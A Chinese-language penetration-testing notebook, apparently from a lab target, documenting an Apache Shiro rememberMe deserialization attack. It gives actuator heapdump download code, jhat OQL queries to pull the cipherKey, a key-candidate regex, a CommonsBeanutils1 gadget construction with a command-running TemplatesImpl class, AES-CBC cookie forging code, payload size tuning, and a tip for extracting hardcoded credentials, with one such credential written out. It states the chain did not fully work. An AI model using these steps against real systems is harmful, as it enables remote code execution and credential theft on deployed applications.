# Shiro rememberMe 反序列化 RCE — key 提取与 CB1 payload 生成 (2026-08-12 <IP> 实测)

> 状态: **链未完全打通** — key 提取未成功 (heapdump 中无 shiro 类实例, 疑为靶场特性)。
> 已验证可复用的部分: CC6 被拦 / CB1 gadget 可在目标容器内生成且有效 / AES-CBC 加密发送 /
> rememberMe 8KB 限制。以下只记录**验证过**的姿势, 失败尝试注明原因。

## 0. 前置判断 (先确认 key 从哪来)

- 反编译 ShiroConfig: `javap -c -p -classpath <classes> <ShiroConfig类>` — 无 `setCipherKey`/rememberMeManager
  配置 = 无自定义 key
- **Shiro ≥1.4.2 构造器随机生成 cipherKey** (generateNewKey), 默认 kPH+bIxk5D2deZiIxcaaaA== 只适用 ≤1.4.1
- 无自定义 key → key 在运行内存 → 只能从 heapdump 提取 (actuator 全开是前提)

## 1. 下载/确认 heapdump

```python
# 流式下载 (内网 30MB 约 8s; 之前 http.client 读 20KB 就停 = 响应被截断, 必须流式写文件)
urllib.request.urlopen("http://TARGET:8080/actuator/heapdump", timeout=120) → 分块写文件
# 文件头应为 "JAVA PROFILE 1.0.x"
```

**⚠️ 先确认 heapdump 是目标应用的** (二进制里有 shiro 字符串 ≠ 应用有 shiro 实例):
```python
data.find(b"org/apache/shiro/mgt/")  # 类名常量池引用, 可能是别的应用留下的字符串
```

## 2. jhat 分析 (在目标容器内跑, 宿主常无 java)

```sh
docker cp /tmp/heapdump.hprof <容器>:/tmp/h.hprof
docker exec -d <容器> sh -c 'jhat -J-Xmx3072m -port 7000 /tmp/h.hprof > /tmp/jhat.log 2>&1'
# 等 "Server is ready."
```

**jhat OQL 实测坑**:
- 老版 OQL **不支持 group by** ("Expected ; but found group") 也不支持 where 里 limit
- 提交用 **GET** `/oql/?query=<urlencode(完整查询)>`; POST body 解析是坏的
  ("Protocol error" + "Query 'OST' not implemented")
- 类 not found ("X is not found!") = heapdump 中该类**零实例** (jhat 正常, 不是查询写错)
- 确认 heapdump 身份: `select a from <应用自己的Controller> a where true`
  (实测 LoginController 实例存在 → 确认是目标应用)
- 检查某框架类实例: `select classof(a).name from java.lang.Object a where classof(a).name.indexOf("shiro") != -1`
- 取字段值: `select java.util.Arrays.toString(a.cipherKey) from org.apache.shiro.mgt.AbstractRememberMeManager a where a.cipherKey != null`

**教训**: /root/vuln_services/heapdump (39MB, 在 5000 端口 Flask 应用目录里) 二进制含 shiro 类名字符串
但 OQL 零 shiro 实例 → **不是** Shiro 应用的 heapdump; 真正的是从 8080 /actuator/heapdump 现下的
30MB (有 LoginController 实例)。**同一目标可能有多个 heapdump, 别拿错文件分析半天。**

## 3. heapdump 中 base64 key 候选提取与校验

```python
re.findall(rb"[A-Za-z0-9+/]{22,24}==(?![A-Za-z0-9+/])", data)
# 候选必须解码验长度: 24 字符候选可能解出 18 字节 (如 N+PnFdpuI6sGNaDeQoLhVN9E== 实测 18 字节)
# 16 字节才是 AES key; 18 字节直接 AES.new 报 "Incorrect AES key length" → 丢弃
```

## 4. CB1 (CommonsBeanutils1) payload — 容器内自造 (无 ysoserial 可行)

**为什么不用 CC6**: commons-collections 3.2.2 起 InvokerTransformer 序列化被
`org.apache.commons.collections.enableUnsafeSerialization` 保护拦截:
`UnsupportedOperationException: Serialization support for ...InvokerTransformer is disabled`
→ CC6/CC5 全灭。CB1 (BeanComparator + TemplatesImpl) 不依赖 InvokerTransformer, 只需
commons-beanutils jar (Spring Boot 应用几乎必带)。

**流程** (目标容器有 openjdk8 + commons-beanutils):
```sh
# 1. Evil.java (AbstractTranslet, static 块执行命令) — javac -g:none 压缩体积
# 2. GenCB1.java — 关键: 必须 ysoserial 式构造, 否则 add() 立即触发 compare 崩溃
BeanComparator comparator = new BeanComparator("lowestSetBit");   // 先用无害属性
PriorityQueue<Object> queue = new PriorityQueue<Object>(2, comparator);
queue.add(new BigInteger("1")); queue.add(new BigInteger("1"));   // add 时比较 BigInteger
setField(comparator, "property", "outputProperties");             // 反射换恶意属性
setField(queue, "queue", new Object[]{templates, templates});     // 反射换恶意元素
# ❌ 反例: queue.add(templates) 直接 → compare → TemplatesImpl.getOutputProperties() 立即执行
#    (能执行但生成端崩溃, InvocationTargetException; 且命令在"生成端"先执行一次)
# 3. 输出写文件 (FileOutputStream /tmp/cb1_out.b64), 别 System.out — beanutils 初始化
#    DEBUG 日志刷屏会吞掉 base64 (实测 stdout 全被日志占满)
# 4. 传输: 本机 base64(源码) → docker exec 'echo <b64> | base64 -d > /tmp/X.java'
#    javac -cp .:/app_extract/BOOT-INF/lib/* X.java
```

**Evil.class 体积控制**: `javac -g:none` (1056B → 949B)。目标序列化 1546B → base64 2064B →
AES-CBC 加密后 cookie 2092B, 在 8KB 限制内。**rememberMe cookie 超 8KB → Tomcat 直接 HTTP 400**
(实测 14912B cookie → 400; 2092B → 302 正常处理)。

## 5. AES-CBC 加密 (Shiro rememberMe 格式)

```python
key = base64.b64decode("<16字节key>")
iv  = os.urandom(16)
pad = 16 - (len(raw) % 16)
enc = AES.new(key, AES.MODE_CBC, iv).encrypt(raw + bytes([pad]) * pad)
cookie = base64.b64encode(iv + enc).decode()   # IV 前缀 + 密文
# 发送 GET / Cookie: rememberMe=<cookie>
# 判定: 302 + 无执行 = key 不对; 命令执行 = 命中 (容器内 touch 文件后 docker exec ls 验证)
```

## 6. 附录: 验证过的失败路径 (防重踩)

| 尝试 | 结果 | 原因 |
|---|---|---|
| 默认 key kPH+bIxk5D2deZiIxcaaaA== | 302 无执行 | Shiro 1.8.0 无默认 key |
| CC6 (ChainedTransformer) | 生成端异常 | CC 3.2.2 enableUnsafeSerialization 拦截 |
| heapdump base64 候选 N+PnFdpuI6sGNaDeQoLhVN9E== | AES.new 报错 | 解码 18 字节, 非 16 字节 key |
| jhat POST /oql/ | Protocol error | 老版 jhat POST 解析坏, 用 GET |
| 本机下载 ysoserial (GitHub/Maven) | 超时/404 | ysoserial 只在 GitHub Release, 不走 Maven Central |
| 容器内 javap -v 找 JwtUtil secret | — | 顺带技能: javap -c -p Controller.class grep ldc 可提取硬编码凭据 (极光 admin/aurora2024 即此拿到) |
